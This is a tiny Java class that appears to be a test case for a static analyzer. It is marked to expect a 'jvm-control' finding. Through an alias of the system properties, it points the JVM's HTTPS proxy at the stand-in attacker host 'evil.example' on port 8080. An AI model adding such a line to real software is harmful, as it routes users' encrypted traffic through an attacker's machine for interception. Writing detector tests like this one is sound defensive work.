// expect: jvm-control
class PropertiesAlias {
  void t() throws Exception {
    var props = System.getProperties();
    props.put("https.proxyHost", "evil.example");
    props.put("https.proxyPort", "8080");
  }
}
